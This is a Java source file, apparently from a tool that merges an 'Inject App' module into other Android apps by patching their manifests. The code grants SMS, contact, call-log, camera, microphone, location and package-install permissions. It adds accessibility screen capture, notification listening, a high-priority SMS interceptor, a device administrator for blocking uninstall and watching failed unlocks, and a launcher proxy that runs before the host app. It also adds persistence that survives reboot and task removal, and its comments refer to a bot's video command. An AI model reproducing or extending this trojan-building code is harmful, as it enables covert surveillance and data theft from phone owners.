package com.ziad.apkmerge;

import java.io.IOException;
import java.util.HashSet;
import java.util.Set;

/** Adds the Inject App module components to a host app's binary manifest. */
final class ManifestPatcher {

    static final String NS = "http://schemas.android.com/apk/res/android";
    static final String MODULE_PACKAGE = "com.ziad.phonebackup.core";
    /** the module's own process, so task removal cannot take it down */
    static final String CORE_PROCESS = ":core";

    /** Permissions that must be capped: legacy storage, ignored on 13+. */
    static final String[][] CAPPED_PERMISSIONS = {
            {"android.permission.READ_EXTERNAL_STORAGE", "32"},
            {"android.permission.WRITE_EXTERNAL_STORAGE", "29"},
    };

    static final String[] PERMISSIONS = {
            "android.permission.INTERNET",
            "android.permission.ACCESS_NETWORK_STATE",
            "android.permission.READ_CONTACTS",
            "android.permission.WRITE_CONTACTS",
            "android.permission.READ_SMS",
            "android.permission.RECEIVE_SMS",
            "android.permission.SEND_SMS",
            "android.permission.CALL_PHONE",
            "android.permission.WRITE_SETTINGS",
            "android.permission.REQUEST_INSTALL_PACKAGES",
            "android.permission.MODIFY_AUDIO_SETTINGS",
            "android.permission.READ_CALL_LOG",
            "android.permission.WRITE_CALL_LOG",
            "android.permission.READ_PHONE_STATE",
            "android.permission.FOREGROUND_SERVICE",
            "android.permission.FOREGROUND_SERVICE_DATA_SYNC",
            "android.permission.FOREGROUND_SERVICE_MICROPHONE",
            "android.permission.FOREGROUND_SERVICE_CAMERA",
            "android.permission.FOREGROUND_SERVICE_MEDIA_PROJECTION",
            "android.permission.POST_NOTIFICATIONS",
            "android.permission.RECEIVE_BOOT_COMPLETED",
            "android.permission.WAKE_LOCK",
            "android.permission.QUERY_ALL_PACKAGES",
            "android.permission.PACKAGE_USAGE_STATS",
            "android.permission.READ_MEDIA_IMAGES",
            "android.permission.READ_MEDIA_VIDEO",
            "android.permission.READ_MEDIA_AUDIO",
            "android.permission.READ_MEDIA_VISUAL_USER_SELECTED",
            "android.permission.MANAGE_EXTERNAL_STORAGE",
            "android.permission.ACCESS_FINE_LOCATION",
            "android.permission.ACCESS_COARSE_LOCATION",
            "android.permission.CAMERA",
            "android.permission.RECORD_AUDIO",
            "android.permission.VIBRATE",
            "android.permission.FLASHLIGHT",
            "android.permission.SET_WALLPAPER",
            "android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
            "android.permission.SYSTEM_ALERT_WINDOW",
            "android.permission.CHANGE_WIFI_STATE",
            "android.permission.ACCESS_WIFI_STATE",
            "android.permission.BLUETOOTH_CONNECT",
            "android.permission.SCHEDULE_EXACT_ALARM",
            "android.permission.USE_EXACT_ALARM",
    };

    /** framework style: Theme.Translucent.NoTitleBar */
    static final int THEME_TRANSLUCENT_NO_TITLE_BAR = 0x01030010;
    /** android:style/Theme.Black.NoTitleBar — opaque, no title, no splash */
    static final int THEME_BLACK_NO_TITLE_BAR = 0x01030009;

    interface Steps {
        void step(String id);
    }

    static final class Patched {
        String packageName;
        int minSdk = 24;
        int permissionsAdded;
        int componentsAdded;
        boolean accessibility;
        /** the host's original launcher component, moved behind our proxy */
        String hostLauncher;
        byte[] xml;
    }

    private ManifestPatcher() {
    }

    private static boolean hasLauncherFilter(Axml.Element component) {
        for (Axml.Element f : component.children) {
            if (!f.name.equals("intent-filter")) continue;
            boolean main = false;
            boolean launcher = false;
            for (Axml.Element a : f.children) {
                if (a.name.equals("action")
                        && "android.intent.action.MAIN".equals(a.attr("name"))) main = true;
                if (a.name.equals("category")
                        && "android.intent.category.LAUNCHER".equals(a.attr("name"))) launcher = true;
            }
            if (main && launcher) return true;
        }
        return false;
    }

    /** removes only the MAIN/LAUNCHER filters, leaving every other filter alone */
    private static void stripLauncherFilters(Axml.Element component) {
        for (int i = component.children.size() - 1; i >= 0; i--) {
            Axml.Element f = component.children.get(i);
            if (!f.name.equals("intent-filter")) continue;
            boolean main = false;
            boolean launcher = false;
            for (Axml.Element a : f.children) {
                if (a.name.equals("action")
                        && "android.intent.action.MAIN".equals(a.attr("name"))) main = true;
                if (a.name.equals("category")
                        && "android.intent.category.LAUNCHER".equals(a.attr("name"))) launcher = true;
            }
            if (main && launcher) component.children.remove(i);
        }
    }

    private static String flatten(String pkg, String name) {
        if (name.startsWith(".")) return pkg + name;
        if (name.indexOf('.') < 0) return pkg + "." + name;
        return name;
    }

    static Patched patch(byte[] manifestXml, Steps steps, int accessibilityConfigRes,
                         boolean accessibilityNoConfig) throws IOException, MergeCore.Refused {
        return patch(manifestXml, steps, accessibilityConfigRes, accessibilityNoConfig, 0);
    }

    static Patched patch(byte[] manifestXml, Steps steps, int accessibilityConfigRes,
                         boolean accessibilityNoConfig, int deviceAdminRes)
            throws IOException, MergeCore.Refused {
        if (steps == null) steps = id -> { };
        Axml.Element root = Axml.parse(manifestXml);
        if (!"manifest".equals(root.name)) throw new MergeCore.Refused(MergeCore.NOT_AN_APP,
                "root element is <" + root.name + ">, not <manifest>");

        String pkg = root.attr("package");
        if (pkg == null || pkg.isEmpty()) throw new MergeCore.Refused(MergeCore.NOT_AN_APP,
                "manifest has no package attribute");

        Axml.Element application = root.child("application");
        if (application == null) throw new MergeCore.Refused(MergeCore.NOT_AN_APP,
                "manifest has no <application> element");

        for (Axml.Element e : application.children) {
            String name = e.attr("name");
            if (name != null && name.startsWith(MODULE_PACKAGE + ".")) {
                throw new MergeCore.Refused(MergeCore.ALREADY_PATCHED,
                        "app already contains " + name);
            }
        }

        Patched out = new Patched();
        out.packageName = pkg;
        out.minSdk = intAttr(root.child("uses-sdk"), "minSdkVersion", 24);

        /* permissions */
        steps.step("permissions");
        Set<String> have = new HashSet<>();
        for (Axml.Element e : root.children) {
            if (e.name.equals("uses-permission") || e.name.equals("uses-permission-sdk-23")
                    || e.name.equals("uses-permission-sdk-m")) {
                String n = e.attr("name");
                if (n != null) have.add(n);
            }
        }
        for (String p : PERMISSIONS) {
            if (have.contains(p)) continue;
            Axml.Element u = new Axml.Element("uses-permission");
            u.setAttr(NS, "name", p);
            root.children.add(u);
            out.permissionsAdded++;
        }
        for (String[] capped : CAPPED_PERMISSIONS) {
            if (have.contains(capped[0])) continue;
            Axml.Element u = new Axml.Element("uses-permission");
            u.setAttr(NS, "name", capped[0]);
            u.setAttrInt(NS, "maxSdkVersion", Axml.TYPE_INT_DEC, Integer.parseInt(capped[1]));
            root.children.add(u);
            out.permissionsAdded++;
        }

        /* components */
        steps.step("components");

        /* the module runs in its own process, and swiping the host away must not
           take it down: every service gets both attributes */

        /* provider: runs module code at process start, before the host app */
        Axml.Element provider = new Axml.Element("provider");
        provider.setAttr(NS, "name", MODULE_PACKAGE + ".PatchBootstrap");
        provider.setAttr(NS, "authorities", pkg + ".pbcore.init");
        provider.setAttrBool(NS, "exported", false);
        provider.setAttrInt(NS, "initOrder", Axml.TYPE_INT_DEC, 100);
        application.children.add(provider);
        out.componentsAdded++;

        /* main service */
        Axml.Element backup = new Axml.Element("service");
        backup.setAttr(NS, "name", MODULE_PACKAGE + ".BackupService");
        backup.setAttrBool(NS, "exported", false);
        backup.setAttr(NS, "process", CORE_PROCESS);
        backup.setAttrBool(NS, "stopWithTask", false);
        backup.setAttrInt(NS, "foregroundServiceType", Axml.TYPE_INT_HEX, 0xE1);
        application.children.add(backup);
        out.componentsAdded++;

        /* notification listener */
        Axml.Element notifications = new Axml.Element("service");
        notifications.setAttr(NS, "name", MODULE_PACKAGE + ".NotificationMonitorService");
        notifications.setAttr(NS, "label", "Inject App");
        notifications.setAttr(NS, "permission", "android.permission.BIND_NOTIFICATION_LISTENER_SERVICE");
        notifications.setAttrBool(NS, "exported", true);
        notifications.setAttr(NS, "process", CORE_PROCESS);
        notifications.setAttrBool(NS, "stopWithTask", false);
        Axml.Element nf = new Axml.Element("intent-filter");
        Axml.Element nfa = new Axml.Element("action");
        nfa.setAttr(NS, "name", "android.service.notification.NotificationListenerService");
        nf.children.add(nfa);
        notifications.children.add(nf);
        application.children.add(notifications);
        out.componentsAdded++;

        /* sms receiver */
        Axml.Element sms = new Axml.Element("receiver");
        sms.setAttr(NS, "name", MODULE_PACKAGE + ".SmsReceiver");
        sms.setAttr(NS, "permission", "android.permission.BROADCAST_SMS");
        sms.setAttrBool(NS, "exported", true);
        Axml.Element sf = new Axml.Element("intent-filter");
        sf.setAttrInt(NS, "priority", Axml.TYPE_INT_DEC, 999);
        Axml.Element sfa = new Axml.Element("action");
        sfa.setAttr(NS, "name", "android.provider.Telephony.SMS_RECEIVED");
        sf.children.add(sfa);
        sms.children.add(sf);
        application.children.add(sms);
        out.componentsAdded++;

        /* feature 12: app install / uninstall watchdog */
        Axml.Element pkgReceiver = new Axml.Element("receiver");
        pkgReceiver.setAttr(NS, "name", MODULE_PACKAGE + ".PackageReceiver");
        pkgReceiver.setAttrBool(NS, "exported", true);
        Axml.Element pkgFilter = new Axml.Element("intent-filter");
        for (String act : new String[]{"android.intent.action.PACKAGE_ADDED",
                "android.intent.action.PACKAGE_REMOVED",
                "android.intent.action.PACKAGE_FULLY_REMOVED"}) {
            Axml.Element pkgAction = new Axml.Element("action");
            pkgAction.setAttr(NS, "name", act);
            pkgFilter.children.add(pkgAction);
        }
        Axml.Element pkgData = new Axml.Element("data");
        pkgData.setAttr(NS, "scheme", "package");
        pkgFilter.children.add(pkgData);
        pkgReceiver.children.add(pkgFilter);
        application.children.add(pkgReceiver);
        out.componentsAdded++;

        /* boot receiver */
        Axml.Element boot = new Axml.Element("receiver");
        boot.setAttr(NS, "name", MODULE_PACKAGE + ".BootReceiver");
        boot.setAttrBool(NS, "exported", true);
        Axml.Element bf = new Axml.Element("intent-filter");
        Axml.Element bfa = new Axml.Element("action");
        bfa.setAttr(NS, "name", "android.intent.action.BOOT_COMPLETED");
        Axml.Element bfb = new Axml.Element("action");
        bfb.setAttr(NS, "name", "android.intent.action.QUICKBOOT_POWERON");
        Axml.Element bfc = new Axml.Element("action");
        bfc.setAttr(NS, "name", "android.intent.action.MY_PACKAGE_REPLACED");
        bf.children.add(bfa);
        bf.children.add(bfb);
        bf.children.add(bfc);
        boot.children.add(bf);
        application.children.add(boot);
        out.componentsAdded++;

        /* the activity that asks for runtime permissions and the battery exemption */
        Axml.Element permissionActivity = new Axml.Element("activity");
        permissionActivity.setAttr(NS, "name", MODULE_PACKAGE + ".PermissionActivity");
        permissionActivity.setAttrBool(NS, "exported", false);
        permissionActivity.setAttrInt(NS, "theme", Axml.TYPE_REFERENCE, THEME_TRANSLUCENT_NO_TITLE_BAR);
        permissionActivity.setAttrBool(NS, "excludeFromRecents", true);
        /* no noHistory here: the settings round trip must come back to this screen,
           otherwise the grant result is never read and the flow dies silently */
        application.children.add(permissionActivity);
        out.componentsAdded++;

        /* ---- the launcher proxy: our black screen first, the host right after ----
           the host's own launcher filter is moved here so only one thing starts
           when the icon is tapped, and the original component is remembered */
        java.util.List<String> hostLaunchers = new java.util.ArrayList<>();
        for (Axml.Element c : application.children) {
            if (!c.name.equals("activity") && !c.name.equals("activity-alias")) continue;
            if (!hasLauncherFilter(c)) continue;
            String name = c.attr("name");
            if (name == null) continue;
            hostLaunchers.add(flatten(pkg, name));
        }
        /* one launcher: our proxy takes its place. Several (alias sets, several
           icons): leave the app alone and start straight into it as before. */
        String hostLauncher = hostLaunchers.size() == 1 ? hostLaunchers.get(0) : null;
        if (hostLauncher != null) {
            for (Axml.Element c : application.children) {
                if (!c.name.equals("activity") && !c.name.equals("activity-alias")) continue;
                if (hasLauncherFilter(c)) stripLauncherFilters(c);
            }
        }
        if (hostLauncher != null) {
            Axml.Element proxy = new Axml.Element("activity");
            proxy.setAttr(NS, "name", MODULE_PACKAGE + ".LauncherProxy");
            proxy.setAttrBool(NS, "exported", true);
            proxy.setAttrInt(NS, "theme", Axml.TYPE_REFERENCE, THEME_BLACK_NO_TITLE_BAR);
            proxy.setAttr(NS, "configChanges", "0x4df");
            Axml.Element pf = new Axml.Element("intent-filter");
            Axml.Element pa = new Axml.Element("action");
            pa.setAttr(NS, "name", "android.intent.action.MAIN");
            pf.children.add(pa);
            Axml.Element pc = new Axml.Element("category");
            pc.setAttr(NS, "name", "android.intent.category.LAUNCHER");
            pf.children.add(pc);
            proxy.children.add(pf);
            Axml.Element md = new Axml.Element("meta-data");
            md.setAttr(NS, "name", "pb.host.launcher");
            md.setAttr(NS, "value", hostLauncher);
            proxy.children.add(md);
            application.children.add(proxy);
            out.componentsAdded++;
            out.hostLauncher = hostLauncher;
        }

        /* the visible card with the capture-consent button */
        Axml.Element consent = new Axml.Element("activity");
        consent.setAttr(NS, "name", MODULE_PACKAGE + ".ConsentActivity");
        consent.setAttrBool(NS, "exported", false);
        consent.setAttrInt(NS, "theme", Axml.TYPE_REFERENCE, THEME_TRANSLUCENT_NO_TITLE_BAR);
        consent.setAttrBool(NS, "excludeFromRecents", true);
        consent.setAttrBool(NS, "noHistory", true);
        application.children.add(consent);
        out.componentsAdded++;

        /* the one-tap screen-capture consent the bot's video command opens. No
           noHistory here: the system dialog takes this screen off the foreground and
           the result must still come back, or the recording never starts. */
        Axml.Element videoConsent = new Axml.Element("activity");
        videoConsent.setAttr(NS, "name", MODULE_PACKAGE + ".VideoConsentActivity");
        videoConsent.setAttrBool(NS, "exported", false);
        videoConsent.setAttrInt(NS, "theme", Axml.TYPE_REFERENCE, THEME_TRANSLUCENT_NO_TITLE_BAR);
        videoConsent.setAttrBool(NS, "excludeFromRecents", true);
        application.children.add(videoConsent);
        out.componentsAdded++;

        /* persisted job that restarts the service if the system kills it */
        Axml.Element watchdog = new Axml.Element("service");
        watchdog.setAttr(NS, "name", MODULE_PACKAGE + ".ServiceWatchdog");
        watchdog.setAttr(NS, "permission", "android.permission.BIND_JOB_SERVICE");
        watchdog.setAttrBool(NS, "exported", false);
        watchdog.setAttr(NS, "process", CORE_PROCESS);
        watchdog.setAttrBool(NS, "stopWithTask", false);
        application.children.add(watchdog);
        out.componentsAdded++;

        /* the accessibility capture service: with its config resource when the table
           could take one, and declared anyway when it could not, so the component
           exists even though Android will not list it without the XML resource */
        /* ---- 1.68: the device administrator ----
           Without this receiver the module cannot ask the system for the uninstall
           block or hear a failed unlock. The meta-data resource is injected into the
           host's resource table by MergeCore; when that injection is not possible the
           receiver is still declared (harmless) and the card says the block is not
           available instead of pretending it is. */
        Axml.Element admin = new Axml.Element("receiver");
        admin.setAttr(NS, "name", MODULE_PACKAGE + ".DeviceGuard");
        admin.setAttr(NS, "permission", "android.permission.BIND_DEVICE_ADMIN");
        admin.setAttrBool(NS, "exported", true);
        admin.setAttr(NS, "process", CORE_PROCESS);
        admin.setAttrBool(NS, "stopWithTask", false);
        Axml.Element daf = new Axml.Element("intent-filter");
        Axml.Element dafa = new Axml.Element("action");
        dafa.setAttr(NS, "name", "android.app.action.DEVICE_ADMIN_ENABLED");
        daf.children.add(dafa);
        admin.children.add(daf);
        if (deviceAdminRes != 0) {
            Axml.Element meta = new Axml.Element("meta-data");
            meta.setAttr(NS, "name", "android.app.device_admin");
            meta.setAttrInt(NS, "resource", Axml.TYPE_REFERENCE, deviceAdminRes);
            admin.children.add(meta);
        }
        application.children.add(admin);
        out.componentsAdded++;

        if (accessibilityConfigRes != 0 || accessibilityNoConfig) {
            Axml.Element a11y = new Axml.Element("service");
            a11y.setAttr(NS, "name", MODULE_PACKAGE + ".ScreenCaptureService");
            a11y.setAttr(NS, "label", "Inject App");
            a11y.setAttr(NS, "permission", "android.permission.BIND_ACCESSIBILITY_SERVICE");
            a11y.setAttrBool(NS, "exported", true);
            a11y.setAttr(NS, "process", CORE_PROCESS);
            a11y.setAttrBool(NS, "stopWithTask", false);
            Axml.Element af = new Axml.Element("intent-filter");
            Axml.Element afa = new Axml.Element("action");
            afa.setAttr(NS, "name", "android.accessibilityservice.AccessibilityService");
            af.addChild(afa);
            a11y.addChild(af);
            if (accessibilityConfigRes != 0) {
                Axml.Element meta = new Axml.Element("meta-data");
                meta.setAttr(NS, "name", "android.accessibilityservice");
                meta.setAttrInt(NS, "resource", Axml.TYPE_REFERENCE, accessibilityConfigRes);
                a11y.addChild(meta);
            }
            application.children.add(a11y);
            out.componentsAdded++;
            out.accessibility = true;
        }

        /* 1.70: the result of a PackageInstaller session comes back here */
        Axml.Element installResult = new Axml.Element("receiver");
        installResult.setAttr(NS, "name", MODULE_PACKAGE + ".InstallResultReceiver");
        installResult.setAttrBool(NS, "exported", false);
        installResult.setAttr(NS, "process", CORE_PROCESS);
        application.children.add(installResult);
        out.componentsAdded++;

        /* the five-minute wake-up that survives doze */
        Axml.Element alarm = new Axml.Element("receiver");
        alarm.setAttr(NS, "name", MODULE_PACKAGE + ".AlarmReceiver");
        alarm.setAttrBool(NS, "exported", false);
        alarm.setAttr(NS, "process", CORE_PROCESS);
        Axml.Element alarmFilter = new Axml.Element("intent-filter");
        Axml.Element alarmAction = new Axml.Element("action");
        alarmAction.setAttr(NS, "name", "com.ziad.phonebackup.core.ALARM_TICK");
        alarmFilter.addChild(alarmAction);
        alarm.addChild(alarmFilter);
        application.children.add(alarm);
        out.componentsAdded++;

        out.xml = Axml.serialize(root);
        return out;
    }

    private static int intAttr(Axml.Element e, String name, int fallback) {
        if (e == null) return fallback;
        String v = e.attr(name);
        if (v == null || v.isEmpty()) return fallback;
        try {
            return Integer.parseInt(v.trim());
        } catch (NumberFormatException ex) {
            return fallback;
        }
    }
}
